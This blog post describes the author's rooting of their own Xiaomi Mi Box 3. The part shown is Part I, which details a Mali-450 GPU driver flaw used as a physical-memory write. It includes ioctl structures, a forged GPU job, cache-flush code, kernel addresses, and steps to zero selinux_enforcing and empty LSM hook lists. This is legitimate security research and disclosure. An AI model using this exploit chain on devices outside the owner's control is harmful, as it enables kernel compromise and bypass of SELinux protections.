---
title: "From a Mali GPU Bug to LineageOS Bring-Up: Owning the Xiaomi Mi Box 3"
date: 2026-12-13
draft: false
slug: rooting-mi-box-3
description: "The complete Xiaomi Mi Box 3 story: a RAM-only kernel root through a Mali GPU bug, the bootloader unlock, a secure-boot bypass built from two U-Boot command-parser flaws, and the bring-up of LineageOS 24.0 on Linux 5.15."
summary: "Three parts in one box: an old ARM Mali driver turned into an 8-byte kernel write to root a locked Xiaomi Mi Box 3 in RAM; the root used to patch the bootloader environment and unlock fastboot; and a disassembly-driven bypass of Amlogic secure boot using U-Boot's own bcb and bootm commands, leading to a custom 5.15 LineageOS recovery bring-up."
tags: ["android", "selinux", "kernel", "exploitation", "mali", "gpu", "root", "xiaomi", "mi-box-3", "amlogic", "lineageos", "secure-boot", "u-boot", "bootloader", "bringup"]
categories: ["cybersecurity", "android"]
toc: true
---

The Mi Box 3 reboots itself every night at four in the morning. That is not a bug. It is a feature of the Cast service, and it is a useful clock for anyone trying to keep a root shell alive on the device: whatever you do lives in RAM, and at four o'clock the RAM is wiped.

The box is a Xiaomi Mi Box 3, model MDZ-16-AB, codename `once`. It runs Android TV 9 on an Amlogic S905 SoC with a Mali-450 MP3 GPU. The bootloader is locked, the boot image is verified, `dm-verity` protects the system partition, SELinux is enforcing, and there is no UART header on the board. On this unit, `adb reboot bootloader` never produced a usable fastboot device. The only reliable transport is adb.

So the question started narrow: **can this box be rooted entirely from an adb shell, using only writes to RAM, without UART, without flashing, and without a tool that can brick it?**

Part I answers that question with a 2013-era GPU driver, a 408-byte job description, and an 8-byte write: the bug, the primitive, the SELinux maze, the address hunt, the final chain, the dead ends, and the limits.

The root shell was only the beginning. Part II uses it to write the Amlogic environment partition and unlock the bootloader: fastboot, a full stock dump, a shared-DTB trap rescued by a signed OTA, and a detour through the password-locked maskrom and U-Boot TPL.

Part III is the climb that followed: reading the disassembled BL2, BL31 and U-Boot binaries to understand the fused Amlogic secure-boot wall, finding two flaws in U-Boot's command parser, building a 1088-byte BCB payload, booting a custom 5.15 recovery, fixing two OSD kernel bugs, teaching the kernel a partition table that only existed in the device tree, and fixing an HDMI PLL left at half speed by an empty stub function.

The article is written for two audiences at once. Every technical part starts with an intuition or an analogy, then goes down to the structures, offsets, registers, addresses, code, and logs.

> **Scope and ethics.** All work was done on a box I own, offline, as a reverse-engineering exercise. This is not a universal jailbreak and is not intended for devices you do not own. Unlocking, modifying, or interfering with hardware you do not control can be illegal and can expose other people's data. Part I is deliberately RAM-only: it does not touch the flash, does not disable verified boot, and disappears on reboot. Part II writes the bootloader environment partition on the same personal device (with the original env and all partitions backed up) to unlock fastboot, then documents the trap and restore paths used while iterating. Part III uses software flaws in the vendor U-Boot's command handling and does not forge AMLSECU signatures or modify the bootloader or environment partitions. If you reproduce any of this, work on your own hardware, keep a recovery path, and do not turn a research primitive into a persistent backdoor.

---

# Part I — Root exploit: from a Mali GPU bug to a RAM root shell

## 1. The contract

A root chain on a locked device is usually a negotiation with the boot chain. You unlock the bootloader, flash a patched boot image, disable verification, and install a superuser daemon. Here, every one of those doors was closed:

- the bootloader is locked and the boot chain is verified;
- `dm-verity` covers the system partition;
- SELinux is enforcing, and the shell domain is unprivileged;
- there is no UART, and the USB port does not enumerate in bootloader mode;
- the box reboots on its own every day around 04:00.

That leaves a much smaller contract:

1. **No UART, no fastboot, no flash.** The only write target is physical RAM.
2. **A failure may crash or reboot the box, but must not brick it.** The kernel is built with `panic_timeout=1`, so an oops reboots in about a second; the flash is untouched.
3. **The result is ephemeral.** A root shell obtained this way lives until the next reboot. That is acceptable for research and for a temporary maintenance session, and it is a useful safety property.
4. **The attack surface is what an ordinary adb shell can open.** On this build, that includes `/dev/mali` and `/dev/ion`.

The last point is the key. Android's SELinux policy gives the `shell` domain access to the GPU and ION device nodes. The GPU driver then accepts a structure from userspace that describes where to map memory. If that structure can name an arbitrary physical address, the GPU becomes a write engine that bypasses the CPU's memory protections entirely.

![Global architecture of the chain](01-architecture.svg)

*Figure 1 — The shape of the chain. Userspace talks to the Mali driver, the GPU writes a kernel physical page, SELinux is turned off, and a usermode helper runs as root.*

## 2. The playground

### 2.1 The device

| Item | Value |
|---|---|
| Model | Xiaomi Mi Box 3, MDZ-16-AB, codename `once` |
| SoC | Amlogic S905, family `gxl`, 4× Cortex-A53 |
| GPU | ARM Mali-450 MP3 (Utgard), pixel and geometry processors |
| Android | Android TV 9, build `PI 3934`, build date 2021-09-28 |
| Security patch | 2021-07-05 |
| Kernel | Linux 4.9.113, arm64 |
| Userspace | 32-bit (armv8l) |
| RAM | 2 GB |
| Boot | locked bootloader, AVB 1.1, `dm-verity`, verified boot green |
| SELinux | enforcing, `u:r:shell:s0` for adb shell |
| ADB serial | `13878580326574` |

The kernel identifies itself in the boot log:

```text
Linux version 4.9.113-g72d7d04-dirty (jenkins@c5-mitv-bsp-build07.bj)
(gcc version 6.3.1 20170109 (Linaro GCC 6.3-2017.02) )
#1 SMP PREEMPT Tue Sep 28 18:17:00 CST 2021
```

The kernel is an Amlogic BSP build, not a generic Android kernel. The source drop is Xiaomi's `MiCode/MiTV_OpenSource`, branch `dangal-p-oss`, with a single commit: `2ecab23dd kernel:oss: push the kernel package of dangal-p-oss`. The local reference build was compiled with Linaro GCC 6.3.1 2017.02, the same toolchain family the vendor used.

It is tempting to assume that the OSS drop and the box binary are the same kernel. They are not. The configs differ in ten places, all in `drivers/` or `sound/`, and the vendor source contains patches that are absent from the public drop (for example `AMLOGIC_DEBUG_FTRACE_PSTORE`). The result is a kernel that is *close* to the reference build, but not identical: `.text` is 0x20000 bytes larger on the box, `.rodata` is 0x16000 bytes larger, and the `.data` and `.bss` sections start 0x30000 bytes later. Those differences are the entire address-hunting problem, and they are why the first half of this project was not exploitation but cartography.

### 2.2 The mitigations, and why most of them do not apply

The kernel config is a useful map of what the defenders expected. It is also a map of what a bus-master DMA primitive simply does not care about.

| Mitigation | Config | What it stops | Why it did not stop this chain |
|---|---|---|---|
| PAN / UAO | `CONFIG_ARM64_PAN=y`, `CONFIG_ARM64_UAO=y` | The kernel dereferencing user pointers directly | We never execute kernel code and never pass a user pointer to the kernel; the GPU reads a physical address |
| Strict kernel RWX | `CONFIG_DEBUG_RODATA=y` (the 4.9 name) | CPU writes to `.text` and `.rodata` | The GPU writes physical memory through its own MMU, bypassing CPU page permissions. We proved it by writing into `.rodata` |
| Hardened usercopy | `CONFIG_HARDENED_USERCOPY=y` | Out-of-bounds `copy_to_user` / `copy_from_user` | Not on our path: there is no usercopy |
| KASLR | `CONFIG_RANDOMIZE_BASE=y` | Static kernel addresses | The bootloader does not pass a `kaslr-seed`; the boot log prints the link-time layout on every boot |
| `kptr_restrict` | `CONFIG_KALLSYMS_ALL=y` | Symbol addresses in `/proc/kallsyms` for unprivileged users | We only need the addresses after we are already uid 0 |
| Module versioning | `CONFIG_MODVERSIONS=y` | Loading a module built against a different tree | We never load a module |
| `dmesg_restrict` | `CONFIG_SECURITY_DMESG_RESTRICT=y` | Reading the kernel log as shell | Not needed; the primitive gives us a write, not a log |
| Panic timeout | `CONFIG_PANIC_TIMEOUT=1` | Long-lived kernel after an oops | This one *did* apply: every mistake reboots the box in about a second, so every write must be exact |
| dm-verity / AVB | boot cmdline | Modifying system or boot | We do not write flash at all |

The important row is the second one. `DEBUG_RODATA` makes `.text` and `.rodata` read-only *for the CPU*. It does not make them read-only for a device that can issue AXI transactions to the memory controller. That distinction is the whole reason a GPU bug is more interesting than a typical kernel bug on a hardened device.

### 2.3 Address translation and the 32/64-bit split

The kernel is arm64 with 39-bit virtual addresses and 4 KiB pages. The linear map starts at `0xffffff8008000000`, so the conversion from a kernel virtual address to a physical address is:

```text
phys = VA - 0xffffff8008000000
```

For example, `_text` at `0xffffff8009080000` is physical `0x01080000`. This formula is used everywhere in the exploit: the GPU bind takes a physical address, while `/proc/kallsyms` and the kernel's own symbols are virtual.

The userspace is 32-bit, but the exploit binaries are **static aarch64**. The kernel is arm64, and a static aarch64 binary runs natively in 64-bit mode without needing a 64-bit Android linker or a 64-bit system image. This matters for the ioctl ABI: the structures and ioctl numbers used here are the native 64-bit ones, not the compat variants a 32-bit process would hit.

## 3. The bug: a GPU bind that trusts the caller

### 3.1 The intuition

Imagine a hotel cloakroom. In the normal flow, you hand the clerk a ticket. The clerk looks up the coat, verifies that the ticket matches an item that was actually deposited, and returns the coat. That is a DMA-BUF bind: the kernel resolves a file descriptor to a `dma_buf` object, follows its scatterlist, pins the pages, and maps *those* pages into the GPU.

The external bind is different. You walk up to the clerk and say: "My coat is in locker 0x2ada000." The clerk writes that number on the wall and lets anyone with a GPU address reach it. There is no check that the locker belongs to you, or that it is a locker at all. That is the bug.

### 3.2 ION, DMA-BUF, and the command buffer

Android 9 still carries ION, the older shared-memory allocator that predates DMA-BUF heaps. On Amlogic, `/dev/ion` exposes several heaps: `vmalloc_ion` (id 0), `cma_ion` (id 4), and `codec_ion` (id 5). The exploit uses the vmalloc heap for small command and calibration buffers.

The allocation sequence is ordinary ION:

```c
struct ion_alloc32 a = { .len = 0x4000, .align = 0x1000,
                         .heap_mask = ION_HEAP_VMALLOC };
ioctl(ion_fd, ION_IOC_ALLOC, &a);          /* 0xc0204900 */
ioctl(ion_fd, ION_IOC_SHARE, &f);          /* 0xc0084904 -> fd */
mmap(NULL, len, PROT_READ | PROT_WRITE, MAP_SHARED, f.fd, 0);
```

Amlogic adds a vendor ioctl on top of ION:

```c
struct meson_phys { int32_t handle; uint32_t addr, size; };
struct ion_custom cu = { .cmd = ION_IOC_MESON_PHYS_ADDR,
                         .arg = (uint64_t)(uintptr_t)&mp };
ioctl(ion_fd, ION_IOC_CUSTOM, &cu);        /* 0xc0104906, cmd 8 */
```

`ION_IOC_MESON_PHYS_ADDR` returns the physical address of the buffer. It is not part of upstream ION, and it is exactly what makes the external bind usable from userspace: without it, we would know a GPU virtual address but not the physical page behind it.

The command buffer is then bound with `BIND_DMA_BUF` at GPU address `0x20000000`:

```c
bind_region(CMD_VA, 0x4000, BIND_DMA_BUF, (uint32_t)cb.fd);
```

This is the legitimate path. The kernel resolves the fd, gets the pages, and maps them. The GPU can now read the render list we wrote there.

### 3.3 The foreign bind

The interesting ioctl is `MALI_IOC_MEM_BIND = 0xc0288302`. The number encodes a 40-byte structure (`0x28`), type `0x83`, command 2. The structure is:

```c
struct mali_bind {
    uint64_t ctx;          /* +0x00, kernel context, trashed on return */
    uint32_t vaddr;        /* +0x08, GPU virtual address to map at */
    uint32_t size;         /* +0x0c, must be page aligned */
    uint32_t flags;        /* +0x10, BIND_DMA_BUF or BIND_EXTERNAL */
    uint32_t padding;      /* +0x14 */
    uint32_t word0;        /* +0x18, phys_addr OR mem_fd, union */
    uint32_t rights;       /* +0x1c */
    uint32_t ext_flags;    /* +0x20 */
    uint32_t pad2;         /* +0x24 */
};                          /* 0x28 = 40 bytes */
```

With `flags = BIND_EXTERNAL` (bit 11), `word0` is not a file descriptor. It is a **physical address supplied by the caller**:

```c
#define BIND_DMA_BUF  (1u << 9)
#define BIND_EXTERNAL (1u << 11)

bind_region(EXT_VA, 0x1000, BIND_EXTERNAL, 0x2ada000);
```

The driver's bind switch has a case for this:

```c
case _MALI_MEMORY_BIND_BACKEND_EXTERNAL_MEMORY:
    mali_allocation->type = MALI_MEM_EXTERNAL;
    mem_backend->type = MALI_MEM_EXTERNAL;
    ret = mali_mem_bind_ext_buf(mali_allocation, mem_backend,
                                args->mem_union.bind_ext_memory.phys_addr,
                                args->mem_union.bind_ext_memory.flags);
```

And `mali_mem_bind_ext_buf()` does the following:

```c
/* Validate the mali physical range */
if (mali_mem_validation_check(phys_addr, size) != _MALI_OSK_ERR_OK)
    return _MALI_OSK_ERR_FAULT;
...
mali_mmu_pagedir_update(session->page_directory, virt, phys, size,
                        MALI_MMU_FLAGS_DEFAULT);
```

The validation function is where the story turns. In the Utgard source drop, it is compiled like this:

```c
_mali_osk_errcode_t mali_mem_validation_check(u32 phys_addr, u32 size)
{
#if 0
    if (phys_addr < (phys_addr + size)) {
        if (/* page alignment and range checks */) {
            return _MALI_OSK_ERR_OK;
        }
    }
    MALI_PRINT_ERROR(("MALI PHYSICAL RANGE VALIDATION ERROR ..."));
    return _MALI_OSK_ERR_FAULT;
#else
    return _MALI_OSK_ERR_OK;
#endif
}
```

The range check is not merely buggy; it is **compiled out**. The `#if 0` is in the source. The validator is still shaped around a single framebuffer range registered at probe time by `mali_mem_validation_add_range()`, but the comparison itself is disabled. The result is a bind path that accepts any physical page.

The technique itself has prior art, and it should be credited clearly. The Amlogic Utgard external-bind + PP write-back path was published for another Amlogic TV box by Luke (`lr-m`) in `RIPMaliUtgard`, and packaged for the Xiaomi MiTV4 by `Yeuoly` in `mitv4-utgard-lpe` (MIT). Amlogic's published `mali-driver` history shows the `#if 0` in `mali_mem_validation.c`; an independent Utgard import (`superna9999/meson_gx_mali_450`) keeps the check. The Mi Box 3 work in this part is a port of that public technique to `once`: its own kernel cartography, an 8-byte write-back configuration on this Mali-450 build, the SELinux and `security_hook_heads` chain, and the tooling described below. Links are in the sources section.

`mali_mmu_pagedir_update()` then writes a PTE into the GPU's page directory. The GPU's MMU translates `0x40000000 + offset` to the physical page, and the GPU's bus master issues the actual memory transaction. The CPU's page tables, PAN, UAO, and `DEBUG_RODATA` are not involved.

![The difference between a legitimate DMA-BUF bind and an external bind](02-mali-bind.svg)

*Figure 2 — The legitimate bind resolves a file descriptor to pages the caller owns. The external bind takes a physical address and writes it into the GPU page table without checking ownership.*

### 3.4 One bind per session

There is an operational quirk: **only one external bind is effective per Mali session**. A second `BIND_EXTERNAL` in the same process does not give a second mapping; it is ignored or overwrites the first. This is not a security feature, just a limitation of the allocation manager in this driver.

The exploit works around it by splitting the chain into separate processes. `pp_poke --pwn` does the SELinux write, then `fork()` + `exec("/proc/self/exe", "--pwnmod")` so the second stage gets a fresh Mali session and a fresh external bind. The final shell tools follow the same rule: each process that needs a new physical page is a new Mali session.

## 4. The primitive: a 408-byte job that paints memory

### 4.1 The intuition

A GPU job is not a shader in the modern sense. On Utgard, it is closer to a tiny painting instruction: userspace fills in a form that says which tile to paint, where the render list is, which clear color to use, and where to write the result back. The driver copies the form into the pixel processor's registers and starts the job. The pixel processor clears a tile, the write-back unit copies the tile to memory, and the job is done.

The form is 408 bytes. That number is not arbitrary: the ioctl number `MALI_IOC_PP_START_JOB = 0xc1988400` encodes a size of `0x198` = 408 bytes. The kernel's `_mali_uk_pp_start_job_s` is exactly that size.

The trick is that the "where to write the result" field is a GPU virtual address. If we bind an arbitrary physical page at that GPU address with `BIND_EXTERNAL`, the write-back unit writes the clear color into that physical page.

### 4.2 The job layout

The structure starts with three fields before the frame registers:

| Offset | Field | Value used |
|---|---|---|
| 0 | `ctx` | kernel context |
| 8 | `user_job_ptr` | `0x7777` |
| 16 | `priority` | 0 |
| 20 | `frame_registers[0]` | render list address |
| 24 | `frame_registers[1]` | render state word address |
| 28 | `frame_registers[2]` | vertex address |
| 32 | `frame_registers[3]` | feature flags |
| 44, 48 | `frame_registers[6]`, `[7]` | clear color 0, low and high |
| 52, 56 | `frame_registers[8]`, `[9]` | clear color 1, low and high |
| 68 | `frame_registers[12]` | fragment stack address |
| 72 | `frame_registers[13]` | stack size and initial value |
| 84, 88 | `frame_registers[16]`, `[17]` | origin X, Y |
| 92 | `frame_registers[18]` | subpixel |
| 96 | `frame_registers[19]` | tiebreak |
| 104 | `frame_registers[21]` | scaling |
| 108 | `frame_registers[22]` | tilebuffer layout |
| 168 | `wb0_registers[0]` | write-back source select |
| 172 | `wb0_registers[1]` | write-back target address |
| 176 | `wb0_registers[2]` | pixel format |
| 180 | `wb0_registers[3]` | anti-aliasing format |
| 184 | `wb0_registers[4]` | layout |
| 188 | `wb0_registers[5]` | scanline length |
| **192** | **`wb0_registers[6]`** | **target flags** |
| 196 | `wb0_registers[7]` | MRT enable |
| 200 | `wb0_registers[8]` | MRT offset |
| 328 | `num_cores` | 1 |
| 352 | `flags` | 0 |
| 396 | `fence.sync_fd` | -1 |
| 400 | `timeline_point_ptr` | userspace `done` flag |

The first 20 bytes are the context, the user job pointer, and the priority. The 23 frame registers start at offset 20. After them come seven `ADDR_FRAME` registers, seven `ADDR_STACK` registers, three banks of twelve write-back registers, four DLBU registers, and the tail fields. The write-back bank 0 begins at 168; its register 6, the target flags, is at `168 + 6 × 4 = 192`.

The job we send is minimal. It sets the render list at `CMD_VA`, a render state word at `CMD_VA + 0x1000`, a fragment stack at `CMD_VA + 0x2000`, a 0x400-entry stack, a clear color, and a write-back target. Everything else is zero.

### 4.3 The render list

The command buffer at `CMD_VA` contains eight 32-bit words:

```c
uint32_t *c = (uint32_t *)cmd_buf;
c[0] = 0;
c[1] = 0xB8000000;
c[2] = 0xE0000002 | (((CMD_VA + 0x3000) >> 3) & ~0xE0000003);
c[3] = 0xB0000000;
c[4] = 0;
c[5] = 0xBC000000;
c[6] = 0;
c[7] = 0;
```

These are Utgard render-state commands. The exact opcode semantics are documented by the Lima reverse-engineering project and by ARM's Mali-450 TRM; for this exploit we do not need to understand every word. We need the sequence that the stock blob emits for a 1×1 clear, because that sequence puts the PP into the state where the write-back unit fires. The `0xB8000000`, `0xB0000000`, and `0xBC000000` words are the commands; the `0xE0000002 | ...` word encodes the address of the next command list, shifted right by three, with the low bits used as flags.

The clear color is formed from the two 32-bit words at offsets 44 and 48 (and repeated at 52 and 56). Eight bytes in, eight bytes out — before the write-back unit's own replication.

![The pixel-processor job pipeline](03-pp-job.svg)

*Figure 3 — A forged 408-byte job drives the PP through its render list, fills the tile buffer with the clear color, and asks WB0 to write it back to a GPU address that maps an arbitrary physical page.*

### 4.4 The 128-byte sledgehammer

The first working write was not surgical. The PP clear path wrote **128 bytes**: sixteen copies of the same 8-byte block, with a measured byte permutation on the way out:

```text
out[i] = in[perm[i]]        perm = {4, 5, 2, 3, 0, 1, 6, 7}
```

To write a desired block `w[8]`, the code pre-permutes it:

```c
for (int i = 0; i < 8; i++)
    in[perm[i]] = w[i];
```

For example, to produce the string `/data/lo` (`2f 64 61 74 61 2f 6c 6f`), the input block becomes `61 2f 61 74 2f 64 6c 6f`:

```text
w    : 2f 64 61 74 61 2f 6c 6f   "/data/lo"
in   : 61 2f 61 74 2f 64 6c 6f
perm :  4  5  2  3  0  1  6  7
out  : 2f 64 61 74 61 2f 6c 6f   "/data/lo"
```

That is enough to write a string into a kernel buffer, but it is a sledgehammer: the 128-byte burst overwrites 120 bytes after the target. On a `modprobe_path` array that is fine, because the array is long and the spill lands inside it. On a single 4-byte variable like `selinux_enforcing`, it is fatal: the spill would zero the adjacent `file_security_cache` and `sel_inode_cache` pointers and crash the kernel.

The first experiments therefore used the 128-byte mode only on arrays with slack, and the `--zero` mode was explicitly bounded to avoid crossing a page. The real breakthrough was finding a way to make the write exactly 8 bytes.

### 4.5 The 8-byte scalpel

The write-back unit has a target-flags register. The exploit swept its value on a private ION page and observed the extent of the write:

| `job[192]` | Effect |
|---|---|
| `0x00` | 128 bytes (16 × 8) |
| `0x01` | no write |
| **`0x02`** | **exactly 8 bytes**, same permutation |
| `0x03` | no write |
| `0x04` | 128 bytes, different permutation |
| `0x08` | 128 bytes, different permutation |
| `0x20` | 128 bytes, value not permuted (`deadbeeffeedface`) |

Bit 1 of `WB Target Flags` truncates the burst to a single 8-byte beat. That is the difference between a weapon that smashes a page and a scalpel that changes one word. The address must be 8-byte aligned; a 4-byte-aligned address is rounded down.

![128-byte mode versus 8-byte mode, and the permutation](04-write-modes.svg)

*Figure 4 — The default clear path replicates an 8-byte block sixteen times. Setting bit 1 of the WB target flags reduces the burst to exactly one 8-byte beat. The permutation is measured and inverted in software.*

### 4.6 Coherence: the CPU is reading a photocopy

There is a second, subtler problem. The GPU writes to DRAM, but the CPU may have a clean copy of the target line in its L1 or L2 cache. The CPU does not snoop the GPU's write, and the GPU does not invalidate the CPU's caches. After a successful GPU write, a CPU read can still return the old value.

The exploit deals with this in three ways:

1. **Evict before the write.** `coherence_sweep()` spawns one thread per online CPU, pins each thread to its CPU, and walks a 2 MB buffer four times. This evicts the target line from every L1 and from the shared L2. If the line was dirty, the eviction writes it back first, so the GPU's write is the last writer.
2. **Flush after the write.** `cache_thrash()` allocates 8 MB and touches one byte per 64-byte line, which evicts the target line again. The `cache_flush()` helper uses `dc civac` on each 64-byte line followed by `dsb sy`.
3. **Read back and retry.** The exploit never assumes the write worked. It reads `/sys/fs/selinux/enforce` in a loop, up to ten times, with a sweep between attempts, until it sees `0`.

The exact ARM64 instructions matter:

```c
static void cache_flush(void *p, size_t n)
{
    uintptr_t a = (uintptr_t)p & ~63ULL;
    uintptr_t e = ((uintptr_t)p + n + 63) & ~63ULL;
    for (; a < e; a += 64)
        asm volatile("dc civac, %0" :: "r"(a) : "memory");
    asm volatile("dsb sy" ::: "memory");
}
```

`dc civac` is "data cache clean and invalidate by virtual address to point of coherency"; `dsb sy` waits for the operation to complete system-wide. Without the barrier, the write-back can still be in flight when the next read happens.

### 4.7 The tool: `pp_poke`

The primitive is packaged in a single static aarch64 binary with several modes:

| Mode | Purpose |
|---|---|
| `pp_poke <phys> <string>` | Write a NUL-terminated string, 8 bytes at a time, in the historical 128-byte mode |
| `--wb8 <phys> <16 hex>` | Exact 8-byte write, with optional `--perm 0/1` |
| `--wb8seq <phys>:<hex> ...` | Several 8-byte writes inside one physical page, one bind |
| `--zero <phys> [--probe] [--tries N]` | Zero the 8-byte target (128-byte spill, bounded to the page), optionally probe `/proc/self/attr/current` |
| `--sweep` | Evict all CPU caches, then read `enforce` and `attr` |
| `--selftest`, `--wb8test` | Calibrate in a private ION page |
| `--pwn` | Write `selinux_enforcing=0`, then re-exec for `modprobe_path` and the trigger |
| `--trigger` | Fire `socket(AF_INET, SOCK_STREAM, 132)` and the `\x7fELF` file |

The self-test is important. Before touching a kernel address, `--selftest` binds one of its own ION pages by physical address, writes a string through the GPU, and verifies the result through the CPU mapping. `--wb8test` goes further: it writes a known pattern at offsets `0x900`, `0x908`, `0x4c8`, `0x6c0`, `0x6c4`, and `0x7f8`, with the permutation on and off and with two origin values, then prints every byte that changed. That is how the permutation and the alignment rules were measured.

## 5. SELinux: the actual wall

Think of SELinux as a nightclub with three things: a guest list (the policy), a notebook at the door (the AVC), and a bouncer (`avc_denied`) who checks the notebook before letting anyone in. Tearing up the guest list only affects new guests; the notebook still remembers the people who were refused. Turning off the bouncer is what changes the outcome for everyone.

### 5.1 Why `modprobe_path` alone fails

The classic Linux privilege-escalation trick is to overwrite `modprobe_path`, the string that the kernel executes when it needs to load a module. Trigger a module request, and the kernel runs your binary as root. On a normal Linux system, that is often the end of the story.

On Android, it is not. `call_modprobe()` calls `call_usermodehelper()`, which creates a kernel thread, gives it the kernel's credentials, and calls `do_execve()` on the path. The thread has uid 0, but its SELinux SID is `SECINITSID_KERNEL` (1). The AOSP policy for Android 9 contains:

```text
neverallow kernel *:file { entrypoint execute_no_trans };
```

This is a hard policy invariant: the `kernel` domain may not execute *any* file, either as a domain entry point or as an execute-without-transition. The helper therefore fails with `EACCES` even when `modprobe_path` points at a perfectly good root binary. The kernel's own thread is not allowed to exec.

The `neverallow` is not a runtime rule that can be overridden by a permissive domain. It is a constraint checked when the policy is compiled. At runtime, the generated AVC rules still deny `kernel` execute access to files. The only ways forward are to change the runtime decision, bypass the decision, or remove the check.

### 5.2 The SELinux decision path

SELinux decisions go through the Access Vector Cache. The key is a triple of source SID, target SID, and target class. On a cache hit, `avc_has_perm()` returns the cached decision immediately. On a miss, `avc_compute_av()` calls `security_compute_av()`, which walks the policy and returns an `av_decision` with an `allowed` bitmap. The result is inserted into the cache.

![The SELinux AVC decision path](05-selinux.svg)

*Figure 5 — Every permission check goes through the AVC. A cache hit returns the stored decision; a miss computes a new one. `avc_denied()` is the last gate, and it is the gate that `selinux_enforcing` controls.*

The code in `security/selinux/ss/services.c` has a shortcut for the uninitialized policy:

```c
void security_compute_av(u32 ssid, u32 tsid, u16 tclass,
                         struct av_decision *avd, ...)
{
    ...
    read_lock(&policy_rwlock);
    avd_init(avd);
    if (!ss_initialized)
        goto allow;
    ...
allow:
    avd->allowed = 0xffffffff;
    goto out;
}
```

If `ss_initialized` is zero, every permission is allowed. `security_compute_sid()` has a similar shortcut: for `SECCLASS_PROCESS`, it returns the source SID unchanged, so a new process inherits the domain of its parent instead of transitioning.

### 5.3 The `ss_initialized` trap

The first idea was to zero `ss_initialized`. It looks perfect: all new decisions are allowed, and process transitions stop happening. It failed for two reasons.

**Reason one: the AVC cache.** `avc_has_perm()` checks the cache before calling `security_compute_av()`. A denial that is already in the cache — for example, the `module_request` denial produced by our own trigger tests — is returned directly, without consulting `ss_initialized`. Zeroing the policy only affects *new* decisions. The old denial keeps winning.

**Reason two: cache-line contention.** `ss_initialized` lives at `0xffffff800aadddc4`, and `policy_rwlock` lives at `0xffffff800aadddc8`. They share a 64-byte cache line. Every SELinux policy read takes `read_lock(&policy_rwlock)`, which performs an atomic add on the lock word. That dirties the line constantly. Even if the GPU write lands, the next CPU write-back can overwrite it with the old line. The exploit would need to win a race against every SELinux check on the system, which is not a race you want to run.

`ss_initialized` was abandoned. The lesson is general: a write primitive is not enough; you also need the target to be quiescent.

### 5.4 The `selinux_enforcing` shortcut

The second idea is much better. `avc_denied()` is the function that turns a denied decision into `-EACCES`:

```c
static noinline int avc_denied(u32 ssid, u32 tsid, u16 tclass,
                               u32 requested, u8 driver, u8 xperm,
                               unsigned flags, struct av_decision *avd)
{
    if (flags & AVC_STRICT)
        return -EACCES;

    if (selinux_enforcing && !(avd->flags & AVD_FLAGS_PERMISSIVE))
        return -EACCES;

    avc_update_node(AVC_CALLBACK_GRANT, requested, driver, xperm,
                    ssid, tsid, tclass, avd->seqno, NULL, flags);
    return 0;
}
```

If `selinux_enforcing` is zero, even a cached denial is converted into a grant: `avc_update_node(AVC_CALLBACK_GRANT, ...)` upgrades the cache entry and returns 0. This is exactly what we need. The check happens *after* the cache lookup, so it does not matter that the denial is already cached. It also does not require touching the policy or the lock.

The target is `selinux_enforcing` at `0xffffff800aada72c`, physical `0x2ada72c`. Its cache line is quiet:

```text
0xffffff800aada728  selinux_secmark_refcount   (int, 0)
0xffffff800aada72c  selinux_enforcing           (int, 1)
0xffffff800aada730  file_security_cache         (pointer, read-only after init)
0xffffff800aada738  sel_inode_cache             (pointer, read-only after init)
```

An 8-byte zero write at `0x2ada728` zeroes `selinux_secmark_refcount` (already 0, harmless) and `selinux_enforcing` (the goal). The two pointers are untouched. This is why the 8-byte mode matters: the 128-byte mode would have destroyed the pointers.

There is one more subtlety. Writing `/sys/fs/selinux/enforce` from userspace does **not** work, even with the file hooks emptied:

```c
if (new_value != selinux_enforcing) {
    length = task_has_security(current, SECURITY__SETENFORCE);
    if (length)
        goto out;
    ...
    selinux_enforcing = new_value;
}
```

`sel_write_enforce()` is not an LSM hook. It calls `task_has_security()`, which calls `avc_has_perm()` directly. While `selinux_enforcing` is 1, that check is denied. You cannot use the sysfs knob to turn enforcement off; you have to write the variable itself. That is what the GPU primitive does.

### 5.5 The hook lists

The third technique is the most surgical, and it is used to get `uid 0` in the first place. The LSM framework keeps one linked list per hook in a global structure:

```c
struct security_hook_heads {
    struct list_head binder_set_context_mgr;
    struct list_head binder_transaction;
    ...
    struct list_head capable;
    ...
    struct list_head task_fix_setuid;
    ...
};
```

Each entry is a `struct list_head` (two pointers, 16 bytes). Each registered LSM hook is a `struct security_hook_list`:

```c
struct security_hook_list {
    struct list_head list;
    struct list_head *head;
    union security_list_options hook;
};
```

`security_add_hooks()` inserts each hook at the tail of its list. When the kernel calls a hook, it uses a macro like this:

```c
#define call_int_hook(FUNC, IRC, ...) ({            \
    int RC = IRC;                                   \
    do {                                            \
        struct security_hook_list *P;               \
        list_for_each_entry(P, &security_hook_heads.FUNC, list) { \
            RC = P->hook.FUNC(__VA_ARGS__);         \
            if (RC != 0)                            \
                break;                              \
        }                                           \
    } while (0);                                    \
    RC;                                             \
})
```

If the list is empty, the loop body never runs, and the hook returns its default value (0 for an integer hook). The check is not removed from the kernel; it is simply never called.

To empty a list, write the address of the head into both `head->next` and `head->prev`. That is two 8-byte writes per hook:

```text
head->next = &head
head->prev = &head
```

![Emptying a security hook list](06-hook-heads.svg)

*Figure 6 — `security_hook_heads` is an array of 197 list heads. Each hook is a node in one of those lists. Pointing both links of a head back at the head makes the list empty, so `call_int_hook()` finds no implementation and returns 0.*

`security_hook_heads` is at `0xffffff800a8b2958`, physical `0x28b2958`. The structure is `0xC50` bytes: 197 members of 16 bytes. The offsets below were verified with a test module using `_Static_assert` against the box's config:

| Hook | Offset | Used for |
|---|---|---|
| `capable` | `0x080` | Make capability checks succeed |
| `bprm_set_creds` | `0x0e0` | Stop domain transitions on exec |
| `bprm_check_security` | `0x0f0` | Stop exec checks |
| `bprm_secureexec` | `0x100` | Stop secure-exec checks |
| `bprm_committing_creds` | `0x110` | Stop credential transition |
| `bprm_committed_creds` | `0x120` | Stop post-exec transition |
| `inode_permission` | `0x3a0` | Write sysctls through procfs |
| `file_permission` | `0x4a0` | Write sysctls through procfs |
| `mmap_file` | `0x4f0` | Map files |
| `file_mprotect` | `0x500` | Change memory protections |
| `file_open` | `0x560` | Open files for writing |
| `kernel_read_file` | `0x600` | Load a module |
| `kernel_module_request` | `0x610` | Trigger a module request |
| `task_fix_setuid` | `0x620` | Let `setuid(0)` succeed |

